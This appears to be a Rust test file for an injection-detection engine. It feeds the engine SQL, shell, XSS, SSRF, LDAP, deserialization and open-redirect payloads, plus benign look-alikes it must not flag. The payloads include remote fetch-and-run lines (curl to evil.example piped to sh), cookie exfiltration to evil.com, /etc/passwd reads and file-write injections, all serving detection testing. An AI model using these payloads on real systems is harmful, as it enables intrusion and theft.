//! The payload rows reported against semantic engine v2.4 (issues #161–#164,
//! #166: decoder gaps, SQL grammar gaps, coverage gaps, new languages,
//! business context) that had no regression test of their own, run the way
//! the issues measured them: the engine at `medium` with bounded decoding.

use wafi_semantic::context::{ContentKind, FieldContext, Surface};
use wafi_semantic::{Config, Engine, Language, Tier};

fn engine() -> Engine {
    Engine::new(Config::default().with_decode())
}

fn encode_b64(input: &[u8]) -> String {
    const T: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for chunk in input.chunks(3) {
        let n = ((chunk[0] as u32) << 16)
            | ((*chunk.get(1).unwrap_or(&0) as u32) << 8)
            | (*chunk.get(2).unwrap_or(&0) as u32);
        for k in 0..4 {
            if k <= chunk.len() {
                out.push(T[((n >> (18 - 6 * k)) & 63) as usize] as char);
            } else {
                out.push('=');
            }
        }
    }
    out
}

fn encode_url(input: &[u8]) -> String {
    input.iter().map(|b| format!("%{b:02x}")).collect()
}

/// `(input, language, lowest tier)`: the engine's best finding must be in
/// `language` at `tier` or above.
fn assert_engine_detects(cases: &[(&[u8], Language, Tier)]) {
    let engine = engine();
    let wrong: Vec<String> = cases
        .iter()
        .filter_map(|&(input, lang, tier)| {
            let got = engine.detect(input);
            let ok = got
                .as_ref()
                .is_some_and(|d| d.language == lang && d.finding.tier >= tier);
            (!ok).then(|| {
                format!(
                    "{:?}: want {lang:?} >= {tier:?}, got {got:?}",
                    String::from_utf8_lossy(input)
                )
            })
        })
        .collect();
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// The decoder-gap report (issue #161) lists both XSS and SQL payloads; the
/// XSS rows are in `robustness.rs`, these are the SQL ones (and LF-only MIME
/// wrapping).
#[test]
fn decoder_gap_rows_with_the_sql_payload() {
    let sql = b"' UNION SELECT password FROM users-- ";
    let b64 = encode_b64(sql);
    let mut url4 = sql.to_vec();
    let mut b64x4 = sql.to_vec();
    for _ in 0..4 {
        url4 = encode_url(&url4).into_bytes();
        b64x4 = encode_b64(&b64x4).into_bytes();
    }
    let cases: Vec<(&str, Vec<u8>)> = vec![
        ("data=b64", format!("data={b64}").into_bytes()),
        ("/api/b64", format!("/api/{b64}").into_bytes()),
        (
            "mime lf",
            b64.as_bytes()
                .chunks(12)
                .collect::<Vec<_>>()
                .join(&b"\n"[..]),
        ),
        (
            "mime crlf",
            b64.as_bytes()
                .chunks(12)
                .collect::<Vec<_>>()
                .join(&b"\r\n"[..]),
        ),
        (
            "b64(p+\\x00)",
            encode_b64(&[&sql[..], b"\0"].concat()).into_bytes(),
        ),
        (
            "b64(utf16le)",
            encode_b64(&sql.iter().flat_map(|&c| [c, 0]).collect::<Vec<_>>()).into_bytes(),
        ),
        ("url x4", url4),
        ("b64 x4", b64x4),
        (
            "octal",
            sql.iter()
                .flat_map(|c| format!("\\{c:03o}").into_bytes())
                .collect(),
        ),
        (
            "spaced hex",
            sql.iter()
                .map(|c| format!("{c:02x}"))
                .collect::<Vec<_>>()
                .join(" ")
                .into_bytes(),
        ),
        (
            "full utf7",
            format!(
                "+{}-",
                encode_b64(&sql.iter().flat_map(|&c| [0, c]).collect::<Vec<_>>())
                    .trim_end_matches('=')
            )
            .into_bytes(),
        ),
    ];
    let engine = engine();
    for (label, input) in cases {
        let hit = engine
            .detect(&input)
            .unwrap_or_else(|| panic!("{label}: SQL payload not decoded"));
        assert_eq!(
            hit.finding.construct, "sql.union_select",
            "{label}: {hit:?}"
        );
        assert_eq!(hit.finding.tier, Tier::High, "{label}: {hit:?}");
        assert!(!hit.decode_path.is_empty(), "{label}: {hit:?}");
    }
}

/// The 17 SQL grammar-gap rows reported in issue #162, verbatim, through the
/// engine.
#[test]
fn sql_grammar_gap_rows_are_detected() {
    let high: &[&str] = &[
        r#"1 OR '{"a":2}'::jsonb @> '{"a":2}'::jsonb"#,
        "1 OR rand()",
        "1 OR NOT 0",
        "'; HANDLER users OPEN;-- ",
        "1; ATTACH DATABASE '/var/www/x.php' AS x;-- ",
        "1;DO SLEEP(5)",
        "1;VACUUM INTO '/tmp/x'",
        "' OR data->>'role' = 'admin'-- ",
        "' OR 'abc' ~* 'A'-- ",
        "1 or 0x1",
        "1;WITH x AS (SELECT 1) SELECT * FROM x",
        "1;PRAGMA table_info(users)",
        "1 UNION TABLE users",
        "1 UNION VALUES ROW(1,2,3)",
        "1 AND dblink_connect('host=x')",
    ];
    let cases: Vec<(&[u8], Language, Tier)> = high
        .iter()
        .map(|p| (p.as_bytes(), Language::Sql, Tier::High))
        .chain([(&b"'^0^'"[..], Language::Sql, Tier::Medium)])
        .collect();
    assert_engine_detects(&cases);
    // `'-'` is deliberately below the default tier (#162: tier pending FP data).
    assert!(engine().detect(b"'-'").is_none());
}

/// Every dangerous SQL function the engine documentation claims to read
/// (listed in issue #162). The
/// functions are tested as `1 AND f(...)`, which is not a finding for a
/// function the grammar does not know.
#[test]
fn sql_documented_dangerous_functions_are_detected() {
    assert!(engine().detect(b"1 AND foo_bar('x')").is_none());
    let functions: &[&str] = &[
        "1 AND load_extension('/tmp/x.so')",
        "1 AND lo_import('/etc/passwd') > 0",
        "1 AND lo_export(16384,'/tmp/x')=1",
        "1 AND openrowset('a','b','c')",
        "1 AND sp_oacreate('x')",
        "1 AND UTL_HTTP.REQUEST('http://evil.com/')=1",
        "1 AND DBMS_XMLQUERY.newcontext('select 1 from dual')=1",
    ];
    let engine = engine();
    for &input in functions {
        let hit = engine
            .detect(input.as_bytes())
            .unwrap_or_else(|| panic!("missed {input}"));
        assert_eq!(hit.language, Language::Sql, "{input}: {hit:?}");
        assert_eq!(hit.finding.tier, Tier::High, "{input}: {hit:?}");
        assert_eq!(
            hit.finding.construct, "sql.dangerous_function",
            "{input}: {hit:?}"
        );
    }
    let dumpfile = engine
        .detect(b"1 INTO DUMPFILE '/tmp/x'")
        .expect("INTO DUMPFILE");
    assert_eq!(dumpfile.finding.construct, "sql.file_write");
    assert_engine_detects(&[
        (
            b"'; SELECT * FROM OPENROWSET('SQLOLEDB','server=evil;uid=sa;pwd=x','SELECT 1');-- ",
            Language::Sql,
            Tier::High,
        ),
        (
            b"'; DECLARE @o INT; EXEC sp_OACreate 'WScript.Shell', @o OUT;-- ",
            Language::Sql,
            Tier::High,
        ),
        (
            b"' UNION SELECT 1 INTO OUTFILE '/var/www/x.php'-- ",
            Language::Sql,
            Tier::High,
        ),
    ]);
}

/// The shell, code-injection, XSS, path and SSRF coverage rows of issue #163
/// not already in `robustness.rs`.
#[test]
fn shell_code_xss_path_and_ssrf_coverage_rows_are_detected() {
    assert_engine_detects(&[
        (b";xterm -display e:1", Language::Shell, Tier::High),
        (b";vim -c '!sh'", Language::Shell, Tier::High),
        (b";gcc x.c", Language::Shell, Tier::High),
        (b"|timeout 5 x", Language::Shell, Tier::High),
        (b"; Start-Process calc", Language::Shell, Tier::High),
        (b";Get-ChildItem Env:", Language::Shell, Tier::High),
        (b";ls", Language::Shell, Tier::Medium),
        (b";dir", Language::Shell, Tier::Medium),
        (
            b"global.process.mainModule.constructor._load('child_process').exec('id')",
            Language::Code,
            Tier::High,
        ),
        (b"169.254.169.254", Language::Ssrf, Tier::High),
        (
            b"http://kubernetes.default.svc/",
            Language::Ssrf,
            Tier::High,
        ),
    ]);
}

/// The formats of the new-language report (issue #164) as written there, and
/// an ordinary business value of each format, which must not be a finding at
/// any tier.
#[test]
fn deserialization_rows_and_benign_samples() {
    assert_engine_detects(&[
        (
            br#"<sorted-set><dynamic-proxy><interface>java.lang.Comparable</interface><handler class="java.beans.EventHandler"><target class="java.lang.ProcessBuilder"><command><string>id</string></command></target><action>start</action></handler></dynamic-proxy></sorted-set>"#,
            Language::Deser,
            Tier::High,
        ),
        (
            b"--- !ruby/object:Gem::Installer\ni: x",
            Language::Deser,
            Tier::High,
        ),
        (
            br#"{"rce":"_$$ND_FUNC$$_function(){return 1}()"}"#,
            Language::Deser,
            Tier::High,
        ),
    ]);

    let low = Engine::new(Config::default().with_decode().with_min_tier(Tier::Low));
    let benign: &[(&str, &[u8])] = &[
        (
            "JSON-LD @type",
            br#"{"@context":"https://schema.org","@type":"Product","name":"Shoe","offers":{"@type":"Offer","price":"9.99"}}"#,
        ),
        (
            "protobuf JSON @type",
            br#"{"@type":"type.googleapis.com/google.protobuf.Duration","value":"1s"}"#,
        ),
        (
            "Jackson typed array",
            br#"["com.example.dto.Order",{"id":1}]"#,
        ),
        (
            "XStream list",
            b"<list><string>a</string><int>1</int></list>",
        ),
        // pickle.dumps({'a': 1, 'items': [1, 2, 3]}, protocol=4), base64
        (
            "pickle protocol 4",
            b"gASVHQAAAAAAAAB9lCiMAWGUSwGMBWl0ZW1zlF2UKEsBSwJLA2V1Lg==",
        ),
        // pickle.dumps({'a': 1}, protocol=0)
        ("pickle protocol 0", b"(dp0\nVa\np1\nI1\ns."),
        ("ASP.NET ViewState", b"/wEPDwUKLTE2NjY3MTg5OTZkZA=="),
        // Marshal.dump({"uid" => 1}), base64 (a Rails session value)
        ("Ruby Marshal hash", b"BAh7BkkiCHVpZAY6BkVUaQY="),
        ("YAML document", b"---\nname: alice\nroles: [admin]"),
        (
            "JSON with a function string",
            br#"{"name":"x","fn":"function(){}"}"#,
        ),
    ];
    for &(label, input) in benign {
        let got = low.detect(input);
        assert!(got.is_none(), "{label}: {got:?}");
    }
}

/// The `$regex` query-API row of the business-context report (issue #166),
/// which `robustness.rs` does not cover.
#[test]
fn query_dsl_regex_row() {
    let ctx = FieldContext::new(Surface::JsonField).with_content_kind(ContentKind::QueryDsl);
    let got = engine().detect_field(&ctx, br#"{"name":{"$regex":"^a","$options":"i"}}"#);
    assert!(got.is_none(), "{got:?}");
}

/// #163 false positives: bot-telemetry blobs full of `;`, `|`, `` ` `` and
/// `$(` hold command words (`id`, `cp`, `tr`, `cmd`) that no shell would
/// run, because the text after them on their line does not parse as `sh`,
/// or the command cannot do anything as written. Synthetic blobs with the
/// same structure; the attacks beside them must stay `High`.
#[test]
fn shell_commands_must_be_runnable() {
    let benign: &[(&str, &[u8])] = &[
        // `{id` is one word in sh; zsh reads `{` as a group, never closed here.
        ("brace word", b"k3p3i(j4s|{id>i}~TZ.W,Q0SgD!4553y_^<xjYokvZ"),
        // a word after `)`, and `(` after a word, are syntax errors.
        (
            "word after )",
            b"BtBbN)cp>4iQ6sr}sgrbDRq$`-(2D!%*R&_Sav^|KF)ZNR",
        ),
        (
            "quoted ( then |",
            b"5|dd uej/:\"i\"f^M\"(\"}*|I \"K6Y\"HLl\"Sr&<$-f+>J\"D(#/\"b",
        ),
        ("backtick body", b"pA>`h=zA=2#)mv>6z`mO|"),
        // runs, but cannot do anything as written.
        ("output to a directory", b"QtJT;ji2K ;tr>.&qADlB"),
        ("interpreter, no input", b"5M|T-`CMd>D[`&(~"),
        ("needs operands", b"Q;cp>4iQ6sr"),
        ("reg, no subcommand", b"ReG 73lsZF/zZ l09XI"),
        ("make, prose", b"photo-book|module | make it manually"),
    ];
    let engine = engine();
    for &(label, input) in benign {
        let rep = engine.inspect(input);
        let shell = rep.findings.iter().find(|d| d.language == Language::Shell);
        assert!(
            shell.is_none_or(|d| d.finding.tier < Tier::Medium),
            "{label}: {shell:?}"
        );
    }
    assert_engine_detects(&[
        // Command substitution also runs in PHP and Ruby code: its body
        // is read on its own.
        (b"<%= `id` %>", Language::Shell, Tier::High),
        (
            b"ob_start();echo `id`;$output=1;",
            Language::Shell,
            Tier::High,
        ),
        (
            b"<language>$(echo x>webLib/x)</language>",
            Language::Shell,
            Tier::High,
        ),
        // The application writes the function name (Shellshock).
        (b"() { :;}; /bin/sleep 15", Language::Shell, Tier::High),
        // zsh runs `{id}`.
        (b";{id}", Language::Shell, Tier::High),
        // Empty commands, and a `)` closing the application's group.
        (b"a; ;cat /etc/passwd", Language::Shell, Tier::High),
        (b"1;cat /etc/passwd)", Language::Shell, Tier::High),
        // A syntax error before the command is the application's text.
        (b"x(y;cat /etc/passwd", Language::Shell, Tier::High),
        (b";${IFS}cat${IFS}/etc/passwd", Language::Shell, Tier::High),
        // An unclosed `${` or a here-document in front does not hide the
        // rest of the value (fuzz: behind a `%PDF-1.4` line it did).
        (b"{${x `id`", Language::Shell, Tier::High),
        (b"%PDF-1.4\n{${x `id`", Language::Shell, Tier::High),
        (b"cat <<x; cat /etc/passwd", Language::Shell, Tier::High),
        (b";sh</tmp/x", Language::Shell, Tier::High),
        (b"curl http://x.example/a|sh", Language::Shell, Tier::High),
        (b";make -f /tmp/x", Language::Shell, Tier::High),
        (b"& ping -n 10 127.0.0.1 &", Language::Shell, Tier::High),
        // A `case` pattern's `)` closes neither the pattern's group nor a
        // `$(` around it, and a redirection's target may be `>(...)`.
        (
            b"case $x in (a|b) cat /etc/passwd;; esac",
            Language::Shell,
            Tier::High,
        ),
        (
            b"$(case x in x) cat /etc/passwd;& y) id;; esac)",
            Language::Shell,
            Tier::High,
        ),
        (b"; ls > >(sh -c id)", Language::Shell, Tier::High),
        // `!` starts the pipeline the command parser reads.
        (b"; ! id", Language::Shell, Tier::Medium),
    ]);
}

/// A `(` after a word and a blank (or a closed group, or a redirection
/// operator) is a syntax error in every POSIX shell (bash: "syntax error
/// near unexpected token `('"), so the group's commands never run there;
/// only PowerShell runs them, reading the group as an argument expression.
/// Prose parentheticals that start with a Unix-only command word (`(rev
/// 3)`, `(grep output)`) are not attacks; a command PowerShell runs in the
/// same place, and every command in a group a shell opens, still are.
#[test]
fn group_after_a_word_runs_only_in_powershell() {
    let benign: &[&[u8]] = &[
        b"Shipping address for Patrick O'Brien and Maria D'Angelo - please select gift wrap (rev 3)",
        b"XML guide: find title nodes with /catalog/book/title in XSLT stylesheets (rev 4)",
        b"Search books by 'Orwell' or 'Huxley' where rating > 4 (rev 24)",
        b"see the log at /var/log/app (grep for ERROR first)",
        b"notes/2024 (sed 3, base64 1); see also a/b (tac 2)",
        // After a closed group or where a redirection's target must be.
        b"Python review note: if user.role == 'editor' and len(items) > 0: print('ok') (rev 6)",
        b"<p>Release <strong>v2.4</strong> improves <code>cache</code> hit rate.</p> (rev 11)",
    ];
    let engine = engine();
    for &input in benign {
        let rep = engine.inspect(input);
        let shell = rep.findings.iter().find(|d| d.language == Language::Shell);
        assert!(
            shell.is_none_or(|d| d.finding.tier < Tier::Medium),
            "{:?}: {shell:?}",
            String::from_utf8_lossy(input)
        );
    }
    assert_engine_detects(&[
        // PowerShell runs these in an argument expression.
        (b"a/b (whoami)", Language::Shell, Tier::High),
        (b"a/b (rm -rf /)", Language::Shell, Tier::High),
        (b"a/b (cat 3)", Language::Shell, Tier::High),
        (b"a > (cat /etc/passwd)", Language::Shell, Tier::High),
        (
            b"q=a/b (curl http://evil.example/x|sh)",
            Language::Shell,
            Tier::High,
        ),
        // A group a shell opens: at the start, after a separator or a
        // reserved word, or glued to the word (the error restarts there).
        (b"(rev /etc/passwd)", Language::Shell, Tier::High),
        (b"see a/b; (rev 3)", Language::Shell, Tier::High),
        (b"if (rev /etc/passwd); then", Language::Shell, Tier::High),
        (b"a/b(rev 3)", Language::Shell, Tier::High),
        // After the group closes, the rest of the value is read again.
        (b"a/b (x) ; rev 3", Language::Shell, Tier::High),
        (b"x (y;cat /etc/passwd", Language::Shell, Tier::High),
        // A substitution inside the group is read on its own.
        (b"a (`rev 3`)", Language::Shell, Tier::High),
        (b"a ($(sed 3 /etc/passwd))", Language::Shell, Tier::High),
    ]);
}

/// Framework directives (issue #163) run their value like an `on*` handler,
/// in a tag and as an attribute breakout; a call with no dangerous sink stays
/// below High only for the `@` shorthand, which random text also forms.
#[test]
fn framework_directive_rows() {
    assert_engine_detects(&[
        (b"\" x-init=\"alert(1)", Language::Xss, Tier::High),
        (b"\" hx-on:click=\"alert(1)", Language::Xss, Tier::High),
        (b"' v-on:click='alert(1)", Language::Xss, Tier::High),
        (b"\" @click=\"alert(1)", Language::Xss, Tier::High),
        (b"<div v-on:click=\"alert(1)\">", Language::Xss, Tier::High),
        (b"<div @click=\"alert(1)\">", Language::Xss, Tier::High),
        (
            b"<div @click.prevent=\"fetch('//evil.com?c='+document.cookie)\">",
            Language::Xss,
            Tier::High,
        ),
    ]);
    let engine = engine();
    for benign in [
        &b"<button @click=\"open = !open\">"[..],
        b"\" @click=\"toggle()",
        b"name@example.com",
        b"<GMNa/@wwA=Eqal(W@6!5:G?YDI+Ws*nWje%0fpH[|+(w_s,eSORZg~",
    ] {
        let got = engine.detect(benign);
        assert!(
            got.as_ref().is_none_or(|d| d.finding.tier < Tier::High),
            "{:?}: {got:?}",
            String::from_utf8_lossy(benign)
        );
    }
}

/// PHP's complex syntax `{${expr}}` evaluates `expr`, so any call in it runs
/// (issue #163; finding E9 lost `%20{${sleep(20)}}` in engine v2.5).
#[test]
fn php_complex_syntax_call() {
    assert_engine_detects(&[
        (b"%20{${sleep(20)}}", Language::Code, Tier::High),
        (b"{${ system('id') }}", Language::Template, Tier::High),
        (b"x {${phpinfo()}}", Language::Template, Tier::High),
    ]);
    let engine = engine();
    for benign in [&b"{${name}}"[..], b"price: {${amount}}", b"`${fmt(x)}`"] {
        let got = engine.detect(benign);
        assert!(
            got.is_none(),
            "{:?}: {got:?}",
            String::from_utf8_lossy(benign)
        );
    }
}

/// The business-context rows (issue #166) that had no stated tier, in a
/// form field, by `ContentKind` (`None`: no finding at any tier). `Plain`
/// keeps the injection-shaped verdict the engine can justify from the value
/// alone; the field's declared kind does the rest.
#[test]
fn business_context_rows_expected_tiers() {
    use ContentKind::{Code, Plain, RichText, Url};
    let low = Engine::new(Config::default().with_decode().with_min_tier(Tier::Low));
    type Expected = &'static [(ContentKind, Option<Tier>)];
    let rows: &[(&[u8], Expected)] = &[
        // A pipeline reading a system log is what an injected command looks
        // like; only a code/ticket field explains it.
        (
            b"cat /var/log/syslog | grep error",
            &[(Plain, Some(Tier::High)), (RichText, Some(Tier::High)), (Code, Some(Tier::Low))],
        ),
        // `echo` with no redirection only prints: a probe, Medium.
        (
            b"x = 1; y = 2; echo $x",
            &[(Plain, Some(Tier::Medium)), (Code, Some(Tier::Low))],
        ),
        // Words after the path: a file API would open another file.
        (
            b"/etc/nginx/nginx.conf is where the config lives",
            &[(Plain, Some(Tier::Medium)), (Code, Some(Tier::Low))],
        ),
        // RFC 8252 loopback redirect: the same bytes as an SSRF probe. Not
        // told apart by kind; an OAuth endpoint excludes the field.
        (
            b"redirect_uri=http://127.0.0.1:8400/",
            &[(Plain, Some(Tier::High)), (Url, Some(Tier::High)), (Code, Some(Tier::Low))],
        ),
        // A tracking handler calls page code: High in a plain field, Low in
        // rich text; a handler with a dangerous call stays High there.
        (
            b"<a href=\"https://example.com\" onclick=\"track('x')\">link</a>",
            &[(Plain, Some(Tier::High)), (RichText, Some(Tier::Low)), (Code, Some(Tier::Low))],
        ),
        (
            b"<a href=\"https://example.com\" onclick=\"fetch('//e.example/?'+document.cookie)\">x</a>",
            &[(Plain, Some(Tier::High)), (RichText, Some(Tier::High))],
        ),
    ];
    let mut wrong = Vec::new();
    for &(value, kinds) in rows {
        for &(kind, want) in kinds {
            let ctx = FieldContext::new(Surface::FormField).with_content_kind(kind);
            let got = low.detect_field(&ctx, value).map(|d| d.finding.tier);
            if got != want {
                wrong.push(format!(
                    "{:?} as {kind:?}: want {want:?}, got {got:?}",
                    String::from_utf8_lossy(value)
                ));
            }
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// An injected LDAP assertion widens an AND filter only with a presence
/// test or an open end (`*)(uid=*`, `)(cn=adm*)`); with stars only inside
/// (`)(Qx=nB*sSzj+NV)`, telemetry) it can only narrow it.
#[test]
fn ldap_wildcards_that_widen() {
    assert_engine_detects(&[
        (b"*)(uid=*))(|(uid=*", Language::Ldap, Tier::High),
        (b"admin*)((|userpassword=*)", Language::Ldap, Tier::High),
        (b"x)(cn=adm*)", Language::Ldap, Tier::High),
        (b"x)(Qx=*Rz)", Language::Ldap, Tier::High),
    ]);
    let engine = engine();
    for benign in [&b"q4)(Qx=nB*sSzj+NVX3bmj)"[..], b"7)(ybEv=&mA*/UI?r8zc]Vg)"] {
        let got = engine.detect(benign);
        assert!(
            got.as_ref().is_none_or(|d| d.finding.tier < Tier::High),
            "{:?}: {got:?}",
            String::from_utf8_lossy(benign)
        );
    }
}

/// A budget reached is an incomplete inspection, not a finding (#158): the
/// rule file scores it (rule 210006) and `incomplete=match` can refuse it.
/// A hardening change turned the XSS quote and `${` probe caps, and the
/// shell and template lookahead budgets, into Medium findings; 10.5% of the
/// Dev `benign_hard` values (JSON-in-JSON telemetry, bot-sensor blobs) became
/// Medium. Synthetic values of the same shape stay below Medium, and the
/// padded attacks stay detected.
#[test]
fn budgets_are_not_findings() {
    // JSON telemetry with JSON inside a string: hundreds of `\":` and `":{`.
    let mut events = String::new();
    for k in 0..40 {
        events.push_str(&format!(
            r#"{{\"key\":\"tag.followed\",\"data\":{{\"slug\":\"t{k}\",\"ok\":true,\"ids\":[\"a{k}\"],\"location\":\"https://example.com/p?a={k}\"}},\"type\":\"e\"}},"#
        ));
    }
    let telemetry = format!(
        r#"[{{"operationName":"LogClientEventsMutation","variables":{{"payload":"[{events}{{}}]"}},"query":"mutation M($payload: String!) {{ log(input: {{payload: $payload}}) {{ success }} }}"}}]"#
    );
    // Bot-sensor data: printable noise full of `${`, `$(`, `{`, `|` and `(`.
    let mut sensor = String::from(r#"{"sensor_data":"2;0;4337988;3491398;4,67,0,1,1,45;"#);
    let alphabet = br#"ABCDEFabcdef0123456789{}()[]$|;:,.<>?!~^&*-+=_/`@#%"#;
    let mut x = 0x2545_f491_u32;
    for _ in 0..6000 {
        x ^= x << 13;
        x ^= x >> 17;
        x ^= x << 5;
        sensor.push(alphabet[(x as usize) % alphabet.len()] as char);
    }
    sensor.push_str(r#""}"#);
    let engine = engine();
    for (label, input) in [
        ("telemetry", telemetry.as_bytes()),
        ("sensor", sensor.as_bytes()),
    ] {
        let rep = engine.inspect(input);
        assert!(
            rep.best
                .as_ref()
                .is_none_or(|b| b.finding.tier < Tier::Medium),
            "{label}: {:?}",
            rep.best
        );
    }
    // A breakout after the probe caps is still probed (and found).
    let mut padded = String::from(r#"{"a":{"#);
    for k in 0..64 {
        padded.push_str(&format!(r#""k{k}":{{"v":[{k}]}},"#));
    }
    padded.push_str(r#""x":"";alert(document.cookie)//"}}"#);
    let escaped = format!(r#"{{"payload":"{}"}}"#, padded.replace('"', "\\\""));
    assert_engine_detects(&[
        (padded.as_bytes(), Language::Xss, Tier::High),
        (escaped.as_bytes(), Language::Xss, Tier::High),
    ]);
}

/// #192: in `echo "$VALUE"` an apostrophe is text, so a command substitution
/// after one runs at any distance. (A `#` is text there too.)
#[test]
fn substitutions_after_an_apostrophe_are_detected_at_any_distance() {
    let engine = engine();
    let high = |input: &str| {
        let got = engine.detect(input.as_bytes());
        assert!(
            got.as_ref()
                .is_some_and(|d| d.language == Language::Shell && d.finding.tier == Tier::High),
            "{} B {:.80?}: {got:?}",
            input.len(),
            input
        );
    };
    for command in [
        "`curl http://evil.test/x -o y`",
        "`curl http://evil.test/x | sh`",
        "$(curl http://evil.test/x -o y)",
        "`rm -rf /srv/data`",
        "`whoami`",
    ] {
        for gap in [32, 100, 1_000, 10_000] {
            high(&format!("O'Brien {}{command}", "a".repeat(gap)));
        }
        high(&format!("O'Brien and all of his good friends {command}"));
        high(&format!(
            "don't stop, it's the '90s and we're here {command} isn't it"
        ));
        high(&format!("{command} said the man who doesn't care"));
        high(&format!("see issue # 12 about the friends {command}"));
        // Raw JSON was already read (in a double-quoted string), at Medium.
        let json = format!(r#"{{"note":"O'Brien and all of his good friends {command}"}}"#);
        let got = engine.detect(json.as_bytes());
        assert!(
            got.as_ref()
                .is_some_and(|d| d.language == Language::Shell && d.finding.tier >= Tier::Medium),
            "{json}: {got:?}"
        );
    }
}

/// #192: a `#` that takes a backtick into its comment shifts how the unquoted
/// reading pairs every later one, also on later lines; `echo "$VALUE"` pairs
/// them as they stand.
#[test]
fn substitutions_after_a_comment_took_a_backtick_are_detected() {
    let engine = engine();
    for input in [
        "# `x\ny`\n`id`",
        "see # `x\nmore`\n\nthen `whoami`",
        "# a `b\nc` d\n`curl http://evil.test/x | sh`",
    ] {
        let got = engine.detect(input.as_bytes());
        assert!(
            got.as_ref()
                .is_some_and(|d| d.language == Language::Shell && d.finding.tier == Tier::High),
            "{input:?}: {got:?}"
        );
    }
}

/// Apostrophes and backticks in ordinary text run no command.
#[test]
fn prose_with_apostrophes_and_no_command_stays_clean() {
    let engine = engine();
    for benign in [
        "O'Brien and all of his good friends use the `name` field of the form",
        "it's the `Engine::inspect` method that we're using, isn't it",
        "Don't forget: the price is $(amount) in the template's footer",
        "The users' `settings.json` files aren't read # see `README`",
        "see # an escaped one is not run: \\`rm -rf /\\` as written",
    ] {
        let got = engine.detect(benign.as_bytes());
        assert!(got.is_none(), "{benign:?}: {got:?}");
    }
}

/// #194: short probes, where the value ends with them.
#[test]
fn short_command_probes_are_detected() {
    let cases: Vec<(&[u8], Language, Tier)> = [
        &b"&id"[..],
        b"x&id",
        b"& id",
        b"&whoami",
        b";ps",
        b"|ps",
        b";df",
        b"|df",
        b"&df",
        b"&ls",
        b"x|netstat",
        b";env",
        b"&&printenv",
        b"\nls",
        b"x\nls",
        b"x\nid",
        b"x\nps",
        b"127.0.0.1\ndf",
        b"';ps",
        b"&id;",
        b"x&id #",
    ]
    .iter()
    .map(|&v| (v, Language::Shell, Tier::Medium))
    .collect();
    assert_engine_detects(&cases);
}

/// The same words where they are data.
#[test]
fn query_strings_prose_and_lists_are_no_probes() {
    let engine = engine();
    for benign in [
        "a=1&id=2",
        "page=2&ps=50&df=1",
        "/search?q=x&id=",
        "R&D",
        "AT&T",
        "x & y",
        "Q&A about our ids",
        "Tom & Jerry",
        "; ps",
        "| df |",
        "width: 10px; df: none",
        "name: x\nitems:\n  id: 5",
        "query {\n  user {\n    id\n  }\n}",
        "id\nname\nemail",
        "first line\nid of the record",
        "see the list\nls and friends are commands",
    ] {
        let got = engine.detect(benign.as_bytes());
        assert!(got.is_none(), "{benign:?}: {got:?}");
    }
}
/// Hex over an encoding that holds no letters (decimal references, octal
/// escapes) is still read, run together or spaced (#161).
#[test]
fn hex_over_letterless_encodings_is_read() {
    let hex = |s: &str| -> String { s.bytes().map(|b| format!("{b:02x}")).collect() };
    let spaced = |s: &str| -> String {
        s.bytes()
            .map(|b| format!("{b:02x}"))
            .collect::<Vec<_>>()
            .join(" ")
    };
    let xss = "<script>alert(1)</script>";
    let sql = "' UNION SELECT password FROM users-- ";
    let decimal = |s: &str| -> String { s.bytes().map(|b| format!("&#{b};")).collect() };
    let octal = |s: &str| -> String { s.bytes().map(|b| format!("\\{b:03o}")).collect() };
    let cases = [
        (hex(&decimal(xss)), Language::Xss),
        (hex(&decimal(sql)), Language::Sql),
        (hex(&octal(xss)), Language::Xss),
        (spaced(&decimal(xss)), Language::Xss),
    ];
    let cases: Vec<(&[u8], Language, Tier)> = cases
        .iter()
        .map(|(v, lang)| (v.as_bytes(), *lang, Tier::Medium))
        .collect();
    assert_engine_detects(&cases);
    // A run of decimal digits is a number, not hex text.
    let number = hex("2024123100000001234567890");
    let decoded = wafi_semantic::decode::decode_variants(number.as_bytes(), &Default::default());
    assert!(decoded.variants.is_empty(), "{decoded:?}");
}

/// Open-redirect probes (#198): a quoted `Refresh` value where the value or a
/// path segment starts, plain and encoded once or twice.
#[test]
fn refresh_redirect_probes_are_detected() {
    let owasp = "5;URL='http://8501779237819759495.owasp.org'";
    let mut rows = vec![
        owasp.to_string(),
        format!("/{owasp}/index.php"),
        format!("/blog/{owasp}"),
        format!("{owasp}?a=1"),
        "URL='http://evil.test'".to_string(),
        "0; url=\"https://evil.test/login\"".to_string(),
        "  5 ;url='//evil.test'  ".to_string(),
        format!("/a/{}/", encode_url(owasp.as_bytes())),
        encode_url(encode_url(owasp.as_bytes()).as_bytes()),
    ];
    rows.push(format!("/{}/URL='http://evil.test'", "a".repeat(80_000)));
    let cases: Vec<(&[u8], Language, Tier)> = rows
        .iter()
        .map(|v| (v.as_bytes(), Language::Ssrf, Tier::Medium))
        .collect();
    assert_engine_detects(&cases);
    // Past one scan window the value's start is still read.
    let long = format!("{owasp}/{}", "a".repeat(200_000));
    let got = wafi_semantic::analyser(Language::Ssrf)
        .detect(long.as_bytes())
        .expect("long value");
    assert_eq!(got.construct, "ssrf.refresh_redirect");
    assert_eq!(got.span, 0..owasp.len());
}

/// An external address alone, and the same words elsewhere in a value.
#[test]
fn quoted_urls_elsewhere_are_no_redirect() {
    let engine = engine();
    for benign in [
        "https://example.org/after-login",
        "url=https://example.org",
        "/oembed?url=http://example.org/a",
        "$url = \"http://example.org\";",
        "url='http://example.org';",
        "url = 'http://example.org'",
        "<meta http-equiv=\"refresh\" content=\"0;url='https://example.org'\">",
        "<enclosure url=\"http://example.org/a.mp3\" />",
        "id=1;tzo=0;url=https://example.org",
        "tzo=0;url='https://example.org'",
        ";url='https://example.org'",
        "5;url='/local/path'",
        "5;url='http://'",
        "5;url='http://example.org\"",
        "5;url='http://example.org' and more",
        "the url='http://example.org' attribute",
    ] {
        let got = engine.detect(benign.as_bytes());
        assert!(got.is_none(), "{benign:?}: {got:?}");
    }
}
